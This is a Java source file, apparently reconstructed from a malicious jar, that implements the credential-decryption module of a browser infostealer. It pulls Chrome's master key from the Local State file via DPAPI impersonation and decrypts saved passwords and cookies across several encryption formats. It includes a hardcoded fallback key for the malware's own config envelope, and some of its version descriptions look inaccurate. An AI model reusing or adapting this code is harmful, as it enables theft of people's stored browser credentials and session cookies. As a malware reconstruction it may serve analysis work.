package dev.spark;

import com.google.gson.JsonObject;
import com.google.gson.JsonElement;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.GeneralSecurityException;
import java.util.Base64;
import java.util.Optional;
import javax.crypto.Cipher;
import javax.crypto.SecretKey;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * ChromiumDecrypt — Decrypt Chrome/Chromium browser credentials (v10/v20/legacy).
 * 
 * Reconstructed from Minesweep.jar (Sparkô + Sparkˢ classes).
 * 
 * Chrome encryption generations:
 *   - Legacy (< Chrome 80): DPAPI directly on each password/cookie
 *   - v10 (Chrome 80-126): AES-256-GCM with key from DPAPI-protected Local State
 *   - v20 (Chrome 127+): AES-256-GCM with PBKDF2-derived key
 * 
 * Encrypted data format:
 *   v10: [3 bytes "v10"] [12 bytes IV] [N bytes ciphertext] [16 bytes GCM tag]
 *   v20: "SPK1." + Base64([16 bytes salt] [12 bytes IV] [N bytes ciphertext])
 */
public class ChromiumDecrypt {

    // =========================================================================
    // Constants
    // =========================================================================

    private static final String V10_PREFIX = "v10";
    private static final String V20_PREFIX = "SPK1.";
    private static final int IV_LEN = 12;
    private static final int GCM_TAG_LEN = 16;
    private static final int GCM_TAG_BITS = 128;
    private static final int SALT_LEN = 16;
    private static final int KEY_LEN = 32;
    private static final int PBKDF2_ITERATIONS = 210000;
    
    private static final String AES_ALGORITHM = "AES";
    private static final String AES_GCM = "AES/GCM/NoPadding";
    private static final String PBKDF2_ALGORITHM = "PBKDF2WithHmacSHA256";
    
    // Fallback key for v20 (from SPARK_REMOTE_CONFIG_KEY env or config)
    private static final String V20_FALLBACK_KEY = 
            "HypeSquad-RemoteCfg-v1-7f3a9c2e4b1d8e6f0a5c3b9d2e7f4a1";

    // =========================================================================
    // Inner Classes
    // =========================================================================

    /**
     * Parsed encrypted key blob from Chrome's encrypted_value field.
     */
    public static class KeyBlobResult {
        public final int version;      // 1, 2, or 3
        public final byte[] iv;        // 12 bytes (v1/v2/v3)
        public final byte[] ciphertext; // encrypted data
        public final byte[] tag;        // 16 bytes GCM tag
        public final byte[] salt;       // 32 bytes (v3 only)
        public final byte[] fallback;   // fallback data (legacy)

        public KeyBlobResult(int version, byte[] iv, byte[] ciphertext, 
                            byte[] tag, byte[] salt, byte[] fallback) {
            this.version = version;
            this.iv = iv;
            this.ciphertext = ciphertext;
            this.tag = tag;
            this.salt = salt;
            this.fallback = fallback;
        }
    }

    /**
     * Result of decrypting the master key from Local State.
     */
    public static class DecryptedKeyResult {
        public final byte[] v10Key;  // AES-256 key for v10 decryption
        public final byte[] v20Key;  // AES-256 key for v20 decryption (if available)

        public DecryptedKeyResult(byte[] v10Key, byte[] v20Key) {
            this.v10Key = v10Key;
            this.v20Key = v20Key;
        }
    }

    // =========================================================================
    // Main Entry Point
    // =========================================================================

    /**
     * Decrypt an encrypted value from Chrome's database.
     * Automatically detects the encryption version (legacy/v10/v20).
     * 
     * @param encryptedValue The encrypted_value bytes from SQLite
     * @param masterKey The AES-256 master key (from Local State)
     * @return Decrypted string, or empty string on failure
     */
    public static String decryptString(byte[] encryptedValue, byte[] masterKey) {
        if (encryptedValue == null || encryptedValue.length == 0) {
            return "";
        }
        if (masterKey == null || masterKey.length != KEY_LEN) {
            return "";
        }

        // Check prefix to determine version
        String prefix = new String(encryptedValue, 0, 
                Math.min(3, encryptedValue.length), StandardCharsets.UTF_8);
        
        boolean isV10 = V10_PREFIX.equals(prefix);
        
        return decryptWithKey(encryptedValue, masterKey, isV10, true);
    }

    /**
     * Decrypt an encrypted value with explicit version flag.
     */
    public static String decryptWithKey(byte[] encryptedValue, byte[] key, 
                                        boolean isV10, boolean stripHeader) {
        if (encryptedValue == null || encryptedValue.length < 31 || 
            key == null || key.length != KEY_LEN) {
            return "";
        }

        try {
            // Extract IV (12 bytes starting at offset 3)
            byte[] iv = new byte[IV_LEN];
            System.arraycopy(encryptedValue, 3, iv, 0, IV_LEN);

            // Calculate ciphertext length (skip v10 prefix + IV, minus GCM tag at end)
            int cipherLen = encryptedValue.length - 3 - IV_LEN - GCM_TAG_LEN;
            if (cipherLen < 0) {
                return "";
            }

            // Extract ciphertext
            byte[] ciphertext = new byte[cipherLen];
            System.arraycopy(encryptedValue, 15, ciphertext, 0, cipherLen);

            // Extract GCM tag (last 16 bytes)
            byte[] tag = new byte[GCM_TAG_LEN];
            System.arraycopy(encryptedValue, 15 + cipherLen, tag, 0, GCM_TAG_LEN);

            // Concatenate ciphertext + tag for GCM decryption
            byte[] cipherWithTag = new byte[ciphertext.length + tag.length];
            System.arraycopy(ciphertext, 0, cipherWithTag, 0, ciphertext.length);
            System.arraycopy(tag, 0, cipherWithTag, ciphertext.length, tag.length);

            // Decrypt with AES-256-GCM
            SecretKeySpec keySpec = new SecretKeySpec(key, AES_ALGORITHM);
            GCMParameterSpec gcmSpec = new GCMParameterSpec(GCM_TAG_BITS, iv);
            Cipher cipher = Cipher.getInstance(AES_GCM);
            cipher.init(Cipher.DECRYPT_MODE, keySpec, gcmSpec);
            
            byte[] decrypted = cipher.doFinal(cipherWithTag);
            
            // If stripHeader is true, skip the first 32 bytes (Chrome's internal header)
            if (stripHeader && decrypted.length >= 32) {
                return new String(decrypted, 32, decrypted.length - 32, StandardCharsets.UTF_8);
            }
            
            return new String(decrypted, StandardCharsets.UTF_8);
        } catch (Exception e) {
            return "";
        }
    }

    // =========================================================================
    // v10 Decryption (Chrome 80-126)
    // =========================================================================

    /**
     * Decrypt a v10-encrypted value using AES-256-GCM.
     * 
     * Format: [3B "v10"] [12B IV] [ciphertext] [16B GCM tag]
     * 
     * @param encryptedValue The encrypted bytes
     * @param key The 32-byte AES key (from Local State)
     * @return Decrypted string
     */
    public static String decryptV10(byte[] encryptedValue, byte[] key) {
        if (encryptedValue == null || encryptedValue.length < 31 || 
            key == null || key.length != KEY_LEN) {
            return "";
        }
        
        // Verify v10 prefix
        String prefix = new String(encryptedValue, 0, 3, StandardCharsets.UTF_8);
        if (!V10_PREFIX.equals(prefix)) {
            return "";
        }
        
        return decryptWithKey(encryptedValue, key, true, false);
    }

    // =========================================================================
    // v20 Decryption (Chrome 127+) — PBKDF2-based
    // =========================================================================

    /**
     * Decrypt a v20-encrypted value using PBKDF2 + AES-256-GCM.
     * 
     * Format: "SPK1." + Base64([16B salt] [12B IV] [ciphertext])
     * 
     * @param encryptedBase64 The "SPK1." + Base64 string
     * @param password The password to derive the key from
     * @return Decrypted string
     */
    public static String decryptV20(String encryptedBase64, String password) 
            throws GeneralSecurityException {
        if (encryptedBase64 == null || !encryptedBase64.startsWith(V20_PREFIX)) {
            throw new GeneralSecurityException("Invalid cipher envelope");
        }
        
        // Base64 decode after "SPK1." prefix
        byte[] decoded = Base64.getDecoder().decode(
                encryptedBase64.substring(V20_PREFIX.length()));
        
        if (decoded.length < 29) { // 16 salt + 12 IV + 1 byte minimum ciphertext
            throw new GeneralSecurityException("Cipher blob too short");
        }
        
        // Parse: [16B salt] [12B IV] [rest is ciphertext]
        ByteBuffer buf = ByteBuffer.wrap(decoded);
        byte[] salt = new byte[SALT_LEN];
        buf.get(salt);
        byte[] iv = new byte[IV_LEN];
        buf.get(iv);
        byte[] ciphertext = new byte[buf.remaining()];
        buf.get(ciphertext);
        
        // Derive AES key using PBKDF2
        SecretKey key = deriveKeyPBKDF2(password.toCharArray(), salt);
        
        // Decrypt with AES-256-GCM
        Cipher cipher = Cipher.getInstance(AES_GCM);
        cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_BITS, iv));
        byte[] decrypted = cipher.doFinal(ciphertext);
        
        return new String(decrypted, StandardCharsets.UTF_8);
    }

    /**
     * Derive an AES-256 key using PBKDF2WithHmacSHA256.
     */
    private static SecretKey deriveKeyPBKDF2(char[] password, byte[] salt) 
            throws GeneralSecurityException {
        PBEKeySpec spec = new PBEKeySpec(password, salt, PBKDF2_ITERATIONS, KEY_LEN * 8);
        SecretKeyFactory factory = SecretKeyFactory.getInstance(PBKDF2_ALGORITHM);
        byte[] keyBytes = factory.generateSecret(spec).getEncoded();
        return new SecretKeySpec(keyBytes, AES_ALGORITHM);
    }

    /**
     * Get the v20 password from environment or config.
     * Falls back to the hardcoded key if not configured.
     */
    private static String getV20Password() {
        String key = System.getenv("SPARK_REMOTE_CONFIG_KEY");
        if (key == null || key.isEmpty()) {
            key = System.getProperty("spark.remote.config.key", "");
        }
        if (key == null || key.isEmpty()) {
            key = V20_FALLBACK_KEY;
        }
        return key;
    }

    // =========================================================================
    // Legacy Decryption (Chrome < 80) — DPAPI direct
    // =========================================================================

    /**
     * Decrypt a legacy-encrypted value using DPAPI directly.
     * Requires impersonation of the target user or SYSTEM.
     * 
     * @param encryptedValue The DPAPI-encrypted blob
     * @return Decrypted string
     */
    public static String decryptLegacy(byte[] encryptedValue) {
        if (encryptedValue == null || encryptedValue.length == 0) {
            return "";
        }
        
        // Legacy values don't have a prefix — just raw DPAPI blob
        byte[] decrypted = ImpersonationHelper.decryptDpapi(encryptedValue);
        if (decrypted == null) {
            return "";
        }
        return new String(decrypted, StandardCharsets.UTF_8);
    }

    // =========================================================================
    // Master Key Extraction from Local State
    // =========================================================================

    /**
     * Extract and decrypt the AES master key from Chrome's Local State file.
     * 
     * The Local State JSON contains:
     *   { "os_crypt": { "encrypted_key": "RFBBU..." } }
     * 
     * The encrypted_key is Base64-encoded, with a "DPAPI" prefix (5 bytes).
     * After stripping the prefix, it's decrypted with CryptUnprotectData().
     * 
     * @param localStatePath Path to the Local State file
     * @return Decrypted key bytes (32 bytes), or empty Optional on failure
     */
    public static Optional<byte[]> getMasterKeyFromLocalState(Path localStatePath) {
        try {
            // Read the Local State JSON
            String json = new String(Files.readAllBytes(localStatePath), StandardCharsets.UTF_8);
            JsonObject root = parseJson(json);
            
            if (root == null || !root.has("os_crypt")) {
                return Optional.empty();
            }
            
            JsonObject osCrypt = root.getAsJsonObject("os_crypt");
            if (osCrypt == null || !osCrypt.has("encrypted_key")) {
                return Optional.empty();
            }
            
            String encryptedKeyB64 = osCrypt.get("encrypted_key").getAsString();
            if (encryptedKeyB64 == null || encryptedKeyB64.isEmpty()) {
                return Optional.empty();
            }
            
            // Base64 decode
            byte[] encryptedKey = Base64.getDecoder().decode(encryptedKeyB64);
            
            // Strip the "DPAPI" prefix (5 bytes: 0x44 0x50 0x41 0x50 0x49)
            if (encryptedKey.length <= 5) {
                return Optional.empty();
            }
            byte[] dpapiBlob = new byte[encryptedKey.length - 5];
            System.arraycopy(encryptedKey, 5, dpapiBlob, 0, dpapiBlob.length);
            
            // Decrypt with DPAPI (requires impersonation)
            byte[] masterKey = ImpersonationHelper.decryptWithImpersonate(dpapiBlob);
            if (masterKey == null || masterKey.length != KEY_LEN) {
                return Optional.empty();
            }
            
            return Optional.of(masterKey);
        } catch (Exception e) {
            return Optional.empty();
        }
    }

    /**
     * Get the full set of decryption keys from Local State.
     * Returns both v10 key and v20 password if available.
     */
    public static Optional<DecryptedKeyResult> getDecryptedKeyFull(Path localStatePath) {
        return getMasterKeyFromLocalState(localStatePath)
                .map(v10Key -> new DecryptedKeyResult(v10Key, null));
    }

    // =========================================================================
    // Encrypted Value Parsing
    // =========================================================================

    /**
     * Parse an encrypted value blob into its components.
     * Handles v1, v2, and v3 formats.
     * 
     * @param encryptedValue The raw encrypted_value bytes
     * @return Parsed KeyBlobResult
     */
    public static KeyBlobResult parseEncryptedBlob(byte[] encryptedValue) {
        if (encryptedValue == null || encryptedValue.length < 9) {
            return new KeyBlobResult(0, null, null, null, null, new byte[0]);
        }

        int offset = 0;
        
        // Read key length (4 bytes, little-endian)
        int keyLen = readIntLE(encryptedValue, offset);
        offset += 4;
        
        int dataOffset = offset + keyLen;
        if (dataOffset + 4 + 1 > encryptedValue.length) {
            return new KeyBlobResult(0, null, null, null, null, new byte[0]);
        }
        
        // Read data length (4 bytes, little-endian)
        int dataLen = readIntLE(encryptedValue, dataOffset);
        dataOffset += 4;
        
        int dataEnd = dataOffset + dataLen;
        
        // Read version byte
        int version = encryptedValue[dataOffset] & 0xFF;
        dataOffset++;
        
        if (version == 1 || version == 2) {
            // v1/v2 format: [version] [12B IV] [32B ciphertext] [16B tag]
            if (dataOffset + IV_LEN + KEY_LEN + GCM_TAG_LEN > encryptedValue.length) {
                return new KeyBlobResult(version, null, null, null, null, new byte[0]);
            }
            
            byte[] iv = new byte[IV_LEN];
            System.arraycopy(encryptedValue, dataOffset, iv, 0, IV_LEN);
            dataOffset += IV_LEN;
            
            byte[] ciphertext = new byte[KEY_LEN];
            System.arraycopy(encryptedValue, dataOffset, ciphertext, 0, KEY_LEN);
            dataOffset += KEY_LEN;
            
            byte[] tag = new byte[GCM_TAG_LEN];
            System.arraycopy(encryptedValue, dataOffset, tag, 0, GCM_TAG_LEN);
            
            return new KeyBlobResult(version, iv, ciphertext, tag, null, null);
            
        } else if (version == 3) {
            // v3 format: [version] [32B salt] [12B IV] [32B ciphertext] [16B tag]
            if (dataOffset + SALT_LEN + IV_LEN + KEY_LEN + GCM_TAG_LEN > encryptedValue.length) {
                return new KeyBlobResult(version, null, null, null, null, new byte[0]);
            }
            
            byte[] salt = new byte[SALT_LEN];
            System.arraycopy(encryptedValue, dataOffset, salt, 0, SALT_LEN);
            dataOffset += SALT_LEN;
            
            byte[] iv = new byte[IV_LEN];
            System.arraycopy(encryptedValue, dataOffset, iv, 0, IV_LEN);
            dataOffset += IV_LEN;
            
            byte[] ciphertext = new byte[KEY_LEN];
            System.arraycopy(encryptedValue, dataOffset, ciphertext, 0, KEY_LEN);
            dataOffset += KEY_LEN;
            
            byte[] tag = new byte[GCM_TAG_LEN];
            System.arraycopy(encryptedValue, dataOffset, tag, 0, GCM_TAG_LEN);
            
            return new KeyBlobResult(version, iv, ciphertext, tag, salt, null);
            
        } else {
            // Legacy/unknown: try to extract 32 bytes from end as fallback
            byte[] fallback = new byte[0];
            if (dataEnd - KEY_LEN >= 0 && dataEnd <= encryptedValue.length) {
                fallback = new byte[KEY_LEN];
                System.arraycopy(encryptedValue, dataEnd - KEY_LEN, fallback, 0, KEY_LEN);
            }
            return new KeyBlobResult(version, null, null, null, null, fallback);
        }
    }

    // =========================================================================
    // Utility Methods
    // =========================================================================

    /**
     * Read a 32-bit little-endian integer from a byte array.
     */
    private static int readIntLE(byte[] data, int offset) {
        return (data[offset] & 0xFF) | 
               ((data[offset + 1] & 0xFF) << 8) | 
               ((data[offset + 2] & 0xFF) << 16) | 
               ((data[offset + 3] & 0xFF) << 24);
    }

    /**
     * Parse a JSON string into a JsonObject.
     */
    private static JsonObject parseJson(String json) {
        try {
            // Uses Gson internally (com.google.gson)
            return com.google.gson.JsonParser.parseString(json).getAsJsonObject();
        } catch (Exception e) {
            return null;
        }
    }

    /**
     * Concatenate two byte arrays.
     */
    private static byte[] concat(byte[] a, byte[] b) {
        byte[] result = new byte[a.length + b.length];
        System.arraycopy(a, 0, result, 0, a.length);
        System.arraycopy(b, 0, result, a.length, b.length);
        return result;
    }
}
